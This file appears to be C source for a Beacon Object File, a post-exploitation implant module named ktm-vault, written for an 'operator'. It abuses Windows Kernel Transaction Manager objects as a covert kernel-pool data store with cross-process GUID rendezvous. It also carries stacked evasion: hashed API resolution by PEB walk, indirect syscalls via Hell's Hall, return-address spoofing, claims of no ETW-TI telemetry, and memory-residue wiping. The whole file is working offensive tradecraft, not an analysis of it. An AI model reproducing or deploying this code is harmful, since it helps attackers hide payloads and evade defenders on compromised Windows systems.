/*
 * ktm-vault -- KTM kernel objects as zero-IO covert data store
 *              with cross-process UOW GUID rendezvous.
 *
 * Novel primitive chain:
 *
 *   1. NtCreateTransaction with a caller-chosen UOW GUID and
 *      TmHandle=NULL creates a transaction under the system default
 *      Transaction Manager.  The GUID at KTRANSACTION+0xb0 acts as
 *      the rendezvous key.
 *
 *   2. NtSetInformationTransaction(TransactionPropertiesInformation,
 *      class=1) writes payload into the Description field stored in
 *      kernel pool via TmpSetTransactionProperties.  For capacity
 *      scaling, create N transactions each carrying up to 128 bytes,
 *      with UOW GUIDs acting as chunk indices.
 *
 *   3. Transaction handles are intentionally kept open in the host
 *      process (handle-leak persistence).  The kernel objects remain
 *      alive as long as the host process holds the handles.
 *
 *   4. Cross-process retrieval: NtOpenTransaction with TmHandle=NULL
 *      searches ALL transaction managers globally by UOW GUID.  Two
 *      unrelated processes rendezvous via a 16-byte GUID without handle
 *      inheritance, named objects, or any traditional IPC.  The receiver
 *      calls NtQueryInformationTransaction(TransactionPropertiesInformation)
 *      to extract the Description.
 *
 *   5. Cleanup: NtOpenTransaction by GUID, NtRollbackTransaction +
 *      NtClose frees all kernel objects and associated pool.  Zero
 *      ETW-TI events generated for any step.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue).  NT syscalls dispatched via Hell's Hall + indirect gadget +
 * return-address spoofing.
 *
 * Persistence model: transaction handles leak into the host process.
 * Data is accessible (store/retrieve) while the host process is alive.
 * The operator MUST run cleanup (mode 3) before the host process exits.
 * This design is compatible with Windows 10 1607+ and all Windows 11
 * builds including Insider Preview 29728+, which restricted volatile TM
 * transaction creation.
 *
 * Modes:
 *   1 (store)    - create transactions, store payload (handles leak)
 *   2 (retrieve) - open transaction(s) by UOW GUID, read Description
 *   3 (cleanup)  - rollback and close all KTM objects
 *
 * Args (packed by operator):
 *   short:  mode (1=store, 2=retrieve, 3=cleanup)
 *   binary: 16-byte base UOW GUID
 *   binary: payload data (store mode only, max 16 KB)
 *
 * x64 only.  Win10 1607+ / Win11 (KTM present in all modern builds).
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* Verbose-guarded error format */
#ifdef VERBOSE
#define EFMT(code, detail) code ": " detail
#else
#define EFMT(code, detail) code
#endif

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll.dll KTM syscall stubs */
#define H_NtCreateTransaction               0xb0ecc001u
#define H_NtSetInformationTransaction       0xf4ab09dfu
#define H_NtQueryInformationTransaction     0x898b8289u
#define H_NtOpenTransaction                 0x1a67517fu
#define H_NtRollbackTransaction             0x5fbc6737u
/* H_NtClose already in resolve.h: 0x8b8e133du */

/* ntdll.dll heap APIs */
#define H_RtlAllocateHeap                   0xc0b381dau
#define H_RtlFreeHeap                       0x70ba71d7u

/* kernelbase.dll */
#define H_GetProcessHeap                    0xc6580d02u

/* ======================================================================
 * NT type definitions (locally defined to avoid SDK dependency)
 * ====================================================================== */

#ifndef NT_SUCCESS
#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)
#endif

typedef struct _KV_UNICODE_STRING {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} KV_UNICODE_STRING;

typedef struct _KV_OBJECT_ATTRIBUTES {
    ULONG               Length;
    HANDLE              RootDirectory;
    KV_UNICODE_STRING  *ObjectName;
    ULONG               Attributes;
    PVOID               SecurityDescriptor;
    PVOID               SecurityQualityOfService;
} KV_OBJECT_ATTRIBUTES;

/* GUID is already defined by windows.h */

/* Use SDK-provided TRANSACTION_PROPERTIES_INFORMATION from winnt.h.
 * We only need the typedef alias for our variable-length buffer trick. */
typedef TRANSACTION_PROPERTIES_INFORMATION KV_TXN_PROPS;

/* Info class value: TransactionPropertiesInformation = 1
 * (from winnt.h TRANSACTION_INFORMATION_CLASS) */
#define KV_TXN_PROPS_CLASS  1

/* OBJ_CASE_INSENSITIVE */
#define KV_OBJ_CASE_INSENSITIVE          0x00000040u

/* Explicit byte offset to the Description field in
 * TRANSACTION_PROPERTIES_INFORMATION: IsolationLevel(4) +
 * IsolationFlags(4) + Timeout(8) + Outcome(4) +
 * DescriptionLength(4) = 24 bytes.
 * Using a constant instead of sizeof avoids MinGW struct
 * padding mismatches with the kernel's expected layout. */
#define KV_TXN_PROPS_DESC_OFF  24u

/* Per-chunk capacity: Description field.
 * The kernel enforces a maximum of 64 WCHARs (128 bytes) for
 * the Description in TRANSACTION_PROPERTIES_INFORMATION.
 * Each payload byte is encoded as one WCHAR, so the maximum
 * raw payload per chunk is 64 bytes. */
#define KV_CHUNK_BYTES  64u

/* Max total payload: 256 chunks * 64 bytes = 16 KB */
#define KV_MAX_CHUNKS   256u
#define KV_MAX_PAYLOAD  (KV_MAX_CHUNKS * KV_CHUNK_BYTES)

/* ======================================================================
 * Function pointer typedefs for NT KTM APIs
 * ====================================================================== */

typedef NTSTATUS (NTAPI *FN_NtCreateTransaction)(
    PHANDLE TransactionHandle,
    ACCESS_MASK DesiredAccess,
    KV_OBJECT_ATTRIBUTES *ObjectAttributes,
    GUID *Uow,
    HANDLE TmHandle,
    ULONG CreateOptions,
    ULONG IsolationLevel,
    ULONG IsolationFlags,
    LARGE_INTEGER *Timeout,
    KV_UNICODE_STRING *Description);

typedef NTSTATUS (NTAPI *FN_NtSetInformationTransaction)(
    HANDLE TransactionHandle,
    ULONG TransactionInformationClass,
    PVOID TransactionInformation,
    ULONG TransactionInformationLength);

typedef NTSTATUS (NTAPI *FN_NtQueryInformationTransaction)(
    HANDLE TransactionHandle,
    ULONG TransactionInformationClass,
    PVOID TransactionInformation,
    ULONG TransactionInformationLength,
    PULONG ReturnLength);

typedef NTSTATUS (NTAPI *FN_NtOpenTransaction)(
    PHANDLE TransactionHandle,
    ACCESS_MASK DesiredAccess,
    KV_OBJECT_ATTRIBUTES *ObjectAttributes,
    GUID *Uow,
    HANDLE TmHandle);

typedef NTSTATUS (NTAPI *FN_NtRollbackTransaction)(
    HANDLE TransactionHandle,
    BOOLEAN Wait);

/* Heap APIs */
typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Syscall entries
 * ====================================================================== */

static SC_ENTRY sc_create_txn;
static SC_ENTRY sc_set_info_txn;
static SC_ENTRY sc_query_info_txn;
static SC_ENTRY sc_open_txn;
static SC_ENTRY sc_rollback_txn;
static SC_ENTRY sc_close;

/* Heap API pointers */
static FN_GetProcessHeap   pGetProcessHeap;
static FN_RtlAllocateHeap  pRtlAllocateHeap;
static FN_RtlFreeHeap      pRtlFreeHeap;

/* cli4bofs EAX zeroing */
static volatile int g_init = 1;

/* ======================================================================
 * Helpers
 * ====================================================================== */

static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

static void bof_cpy(volatile BYTE *dst, const BYTE *src, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = src[i];
}

static PVOID heap_alloc(SIZE_T sz)
{
    return pRtlAllocateHeap(pGetProcessHeap(), 0, sz);
}

static void heap_free(PVOID p)
{
    if (p) pRtlFreeHeap(pGetProcessHeap(), 0, p);
}

/* Increment a GUID's last bytes to form a chunk index.
 * Modifies Data4[6..7] as a 16-bit big-endian counter. */
static void guid_set_index(GUID *g, const GUID *base, UINT32 idx)
{
    bof_cpy((volatile BYTE *)g, (const BYTE *)base, sizeof(GUID));
    g->Data4[6] = (unsigned char)((idx >> 8) & 0xFF);
    g->Data4[7] = (unsigned char)(idx & 0xFF);
}

/* ======================================================================
 * resolve_all -- resolve every API we need.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_all(PVOID ntdll, PVOID kb)
{
    /* NT syscalls via Hell's Hall */
    if (!sc_resolve(ntdll, H_NtCreateTransaction, &sc_create_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtSetInformationTransaction, &sc_set_info_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtQueryInformationTransaction, &sc_query_info_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtOpenTransaction, &sc_open_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtRollbackTransaction, &sc_rollback_txn))
        return 0;
    if (!sc_resolve(ntdll, H_NtClose, &sc_close))
        return 0;

    if (!sc_init_gadget(ntdll)) return 0;
    init_spoof(sc_close.fn_addr);

    /* Heap APIs */
    pGetProcessHeap = (FN_GetProcessHeap)
        resolve_export(kb, H_GetProcessHeap);
    pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    if (!pGetProcessHeap || !pRtlAllocateHeap || !pRtlFreeHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * do_store -- create transactions under the default TM, store payload
 *             in Description fields across N chunks.
 *
 * Transaction handles are intentionally NOT closed.  They leak into
 * the host process handle table, keeping the kernel objects alive.
 * This is the persistence mechanism: data is accessible via
 * NtOpenTransaction by GUID as long as the host process is running.
 * The operator MUST run cleanup (mode 3) before the host exits.
 *
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int do_store(const GUID *baseGuid, const BYTE *payload, UINT32 payloadLen)
{
    NTSTATUS st;
    UINT32   nChunks, i;
    UINT32   offset;
    UINT32   nOpened = 0;
    HANDLE   openedTxn[KV_MAX_CHUNKS];
    KV_OBJECT_ATTRIBUTES oa;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);
    bof_zero((volatile BYTE *)openedTxn, sizeof(openedTxn));

    nChunks = (payloadLen + KV_CHUNK_BYTES - 1) / KV_CHUNK_BYTES;
    if (nChunks == 0) nChunks = 1;

    offset = 0;
    for (i = 0; i < nChunks; i++) {
        HANDLE hTxn = NULL;
        GUID   chunkGuid;
        UINT32 chunkLen;
        UINT32 descWchars;
        UINT32 infoBufSize;
        BYTE  *pInfo;

        guid_set_index(&chunkGuid, baseGuid, i);

        chunkLen = payloadLen - offset;
        if (chunkLen > KV_CHUNK_BYTES)
            chunkLen = KV_CHUNK_BYTES;

        /* Create transaction under the default TM (TmHandle=NULL).
         * Access: SET_INFORMATION for writing Description,
         *         QUERY_INFORMATION for retrieval verification,
         *         ROLLBACK for cleanup. */
        st = ISYSCALL10(&sc_create_txn,
            &hTxn,
            (ULONG_PTR)(TRANSACTION_SET_INFORMATION |
                         TRANSACTION_QUERY_INFORMATION |
                         TRANSACTION_ROLLBACK),
            &oa,
            &chunkGuid,
            (ULONG_PTR)0,                   /* TmHandle = NULL (default) */
            (ULONG_PTR)0,                   /* CreateOptions */
            (ULONG_PTR)0,                   /* IsolationLevel */
            (ULONG_PTR)0,                   /* IsolationFlags */
            (ULONG_PTR)0,                   /* Timeout */
            (ULONG_PTR)0);                  /* Description */

        if (!NT_SUCCESS(st) || !hTxn) {
            BeaconPrintf(CALLBACK_ERROR,
                EFMT("s3", "txn %u 0x%08x"), i, (unsigned)st);
            goto store_fail;
        }

        openedTxn[nOpened++] = hTxn;

        /* Build TRANSACTION_PROPERTIES_INFORMATION buffer manually
         * using the explicit field offset to avoid struct padding
         * mismatches between MinGW and the kernel.  Each payload
         * byte is stored as the low byte of a WCHAR. */
        descWchars = chunkLen;
        infoBufSize = KV_TXN_PROPS_DESC_OFF +
                      (descWchars * sizeof(WCHAR));

        pInfo = (BYTE *)heap_alloc(infoBufSize);
        if (!pInfo) {
            BeaconPrintf(CALLBACK_ERROR, EFMT("s4", "alloc"));
            goto store_fail;
        }
        bof_zero((volatile BYTE *)pInfo, infoBufSize);

        /* DescriptionLength at offset 20 */
        *(ULONG *)(pInfo + 20) = descWchars * sizeof(WCHAR);

        /* Encode: each byte -> one WCHAR at offset 24+ */
        {
            UINT32 j;
            WCHAR *desc = (WCHAR *)(pInfo + KV_TXN_PROPS_DESC_OFF);
            for (j = 0; j < chunkLen; j++) {
                desc[j] = (WCHAR)payload[offset + j];
            }
        }

        /* NtSetInformationTransaction(TransactionPropertiesInformation)
         * writes the Description into kernel pool via
         * TmpSetTransactionProperties. */
        st = ISYSCALL4(&sc_set_info_txn,
            hTxn,
            (ULONG_PTR)KV_TXN_PROPS_CLASS,
            pInfo,
            (ULONG_PTR)infoBufSize);

        heap_free(pInfo);

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR,
                EFMT("s5", "set %u 0x%08x"), i, (unsigned)st);
            goto store_fail;
        }

        /* Handle intentionally NOT closed.  It leaks into the host
         * process, keeping the transaction object alive in kernel
         * pool.  NtOpenTransaction by GUID will find it from any
         * process while the host process is running. */
        offset += chunkLen;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "stored %u bytes in %u chunks",
        payloadLen, nChunks);
    return 1;

store_fail:
    /* On failure, rollback and close all transaction handles opened
     * so far to avoid orphaned kernel objects. */
    for (i = 0; i < nOpened; i++) {
        if (openedTxn[i]) {
            ISYSCALL2(&sc_rollback_txn, openedTxn[i],
                (ULONG_PTR)1 /* Wait=TRUE */);
            ISYSCALL1(&sc_close, openedTxn[i]);
        }
    }
    return 0;
}

/* ======================================================================
 * do_retrieve -- open transactions by UOW GUID globally, extract
 *                Description payload, output via BeaconOutput.
 *
 * The first chunk stores the total payload length in the first 4
 * bytes of Description (or we iterate until NtOpenTransaction fails).
 * ====================================================================== */

static int do_retrieve(const GUID *baseGuid)
{
    NTSTATUS st;
    BYTE    *outBuf  = NULL;
    UINT32   outSize = 0;
    UINT32   outCap  = 0;
    UINT32   i;
    KV_OBJECT_ATTRIBUTES oa;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    /* Pre-allocate output buffer (max payload) */
    outCap = KV_MAX_PAYLOAD;
    outBuf = (BYTE *)heap_alloc(outCap);
    if (!outBuf) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r0", "alloc"));
        return 0;
    }
    bof_zero((volatile BYTE *)outBuf, outCap);

    /* Iterate over chunk indices until NtOpenTransaction fails
     * (meaning no more chunks). */
    for (i = 0; i < KV_MAX_CHUNKS; i++) {
        HANDLE hTxn = NULL;
        GUID   chunkGuid;
        BYTE   queryBuf[KV_TXN_PROPS_DESC_OFF +
                         (KV_CHUNK_BYTES * sizeof(WCHAR)) + 64];
        ULONG  retLen = 0;
        UINT32 descWchars;
        UINT32 chunkBytes;
        UINT32 j;
        WCHAR *desc;

        guid_set_index(&chunkGuid, baseGuid, i);

        /* NtOpenTransaction with TmHandle=NULL searches ALL transaction
         * managers globally by UOW GUID.  This is the cross-process
         * rendezvous mechanism. */
        st = ISYSCALL5(&sc_open_txn,
            &hTxn,
            (ULONG_PTR)TRANSACTION_QUERY_INFORMATION,
            &oa,
            &chunkGuid,
            (ULONG_PTR)0);  /* TmHandle = NULL -> global search */

        if (!NT_SUCCESS(st) || !hTxn) {
            /* No more chunks */
            break;
        }

        /* Query Description */
        bof_zero((volatile BYTE *)queryBuf, sizeof(queryBuf));

        st = ISYSCALL5(&sc_query_info_txn,
            hTxn,
            (ULONG_PTR)KV_TXN_PROPS_CLASS,
            queryBuf,
            (ULONG_PTR)sizeof(queryBuf),
            &retLen);

        ISYSCALL1(&sc_close, hTxn);

        if (!NT_SUCCESS(st)) {
            BeaconPrintf(CALLBACK_ERROR,
                EFMT("r1", "query %u 0x%08x"), i, (unsigned)st);
            break;
        }

        /* Decode: read DescriptionLength at offset 20, then each
         * WCHAR at offset 24+ -> one byte (low byte) */
        descWchars = *(ULONG *)(queryBuf + 20) / sizeof(WCHAR);
        chunkBytes = descWchars;
        if (chunkBytes > KV_CHUNK_BYTES) chunkBytes = KV_CHUNK_BYTES;
        desc = (WCHAR *)(queryBuf + KV_TXN_PROPS_DESC_OFF);

        if (outSize + chunkBytes > outCap) {
            /* Exceeded buffer, truncate */
            chunkBytes = outCap - outSize;
        }

        for (j = 0; j < chunkBytes; j++) {
            outBuf[outSize + j] = (BYTE)(desc[j] & 0xFF);
        }
        outSize += chunkBytes;

        /* If this chunk was less than full, it was the last one */
        if (chunkBytes < KV_CHUNK_BYTES) {
            break;
        }
    }

    if (outSize == 0) {
        BeaconPrintf(CALLBACK_ERROR, EFMT("r2", "no data"));
        heap_free(outBuf);
        return 0;
    }

    /* Output retrieved data */
    BeaconOutput(CALLBACK_OUTPUT, (const char *)outBuf, (int)outSize);
    BeaconPrintf(CALLBACK_OUTPUT, "retrieved %u bytes from %u chunks",
        outSize, i);

    heap_free(outBuf);
    return 1;
}

/* ======================================================================
 * do_cleanup -- open and rollback all chunk transactions by UOW GUID,
 *               freeing kernel objects.
 * ====================================================================== */

static int do_cleanup(const GUID *baseGuid)
{
    UINT32   i;
    UINT32   cleaned = 0;
    KV_OBJECT_ATTRIBUTES oa;

    bof_zero((volatile BYTE *)&oa, sizeof(oa));
    oa.Length = sizeof(oa);

    for (i = 0; i < KV_MAX_CHUNKS; i++) {
        HANDLE   hTxn = NULL;
        GUID     chunkGuid;
        NTSTATUS st;

        guid_set_index(&chunkGuid, baseGuid, i);

        st = ISYSCALL5(&sc_open_txn,
            &hTxn,
            (ULONG_PTR)(TRANSACTION_QUERY_INFORMATION |
                         TRANSACTION_ROLLBACK),
            &oa,
            &chunkGuid,
            (ULONG_PTR)0);  /* TmHandle = NULL -> global search */

        if (!NT_SUCCESS(st) || !hTxn)
            break;

        /* Rollback the transaction, which frees the kernel object
         * and all associated pool allocations (including Description). */
        ISYSCALL2(&sc_rollback_txn, hTxn, (ULONG_PTR)1 /* Wait=TRUE */);
        ISYSCALL1(&sc_close, hTxn);
        cleaned++;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "cleaned %u chunks", cleaned);
    return 1;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
    /* Null-args guard.  COFFLoader passes go(NULL, 0) with no arguments.
     * Minimum: short (2) + binary length prefix (4) + 16-byte GUID = 22 */
    if (!args || len < 22) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0;
        return;
    }

#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    {
    datap   parser;
    short   mode;
    BYTE   *guidBuf  = NULL;
    BYTE   *payload  = NULL;
    int     payloadLen = 0;
    GUID    baseGuid;
    PVOID   ntdll = NULL;
    PVOID   kb    = NULL;

    /* ---- Parse args ---- */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);

    {
        int guidExtLen = 0;
        guidBuf = (BYTE *)BeaconDataExtract(&parser, &guidExtLen);
        if (!guidBuf || guidExtLen < 16) {
            BeaconPrintf(CALLBACK_ERROR, "no guid");
            g_init = 0; return;
        }
        bof_cpy((volatile BYTE *)&baseGuid, guidBuf, 16);
    }

    if (mode == 1) {
        /* Store mode: payload is required */
        payload = (BYTE *)BeaconDataExtract(&parser, &payloadLen);
        if (!payload || payloadLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
        if ((UINT32)payloadLen > KV_MAX_PAYLOAD) {
            BeaconPrintf(CALLBACK_ERROR, "too large");
            g_init = 0; return;
        }
    } else if (mode != 2 && mode != 3) {
        BeaconPrintf(CALLBACK_ERROR, "bad mode");
        g_init = 0; return;
    }

    /* ---- Module resolution (PEB walk, zero strings) ---- */
    ntdll = resolve_module(H_NTDLL_DLL);
    kb    = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !kb) {
        BeaconPrintf(CALLBACK_ERROR, "module");
        g_init = 0; return;
    }

    /* ---- Resolve all APIs ---- */
    if (!resolve_all(ntdll, kb)) {
        BeaconPrintf(CALLBACK_ERROR, "resolve");
        g_init = 0; return;
    }

    /* ---- Dispatch by mode ---- */
    switch (mode) {
    case 1:
        do_store(&baseGuid, payload, (UINT32)payloadLen);
        break;
    case 2:
        do_retrieve(&baseGuid);
        break;
    case 3:
        do_cleanup(&baseGuid);
        break;
    }

    /* Zero syscall entries to prevent memory residue. */
    bof_zero((volatile BYTE *)&sc_create_txn,      sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_set_info_txn,    sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_query_info_txn,  sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_open_txn,        sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_rollback_txn,    sizeof(SC_ENTRY));
    bof_zero((volatile BYTE *)&sc_close,           sizeof(SC_ENTRY));

    g_init = 0;
    }
#endif /* _WIN64 */
}
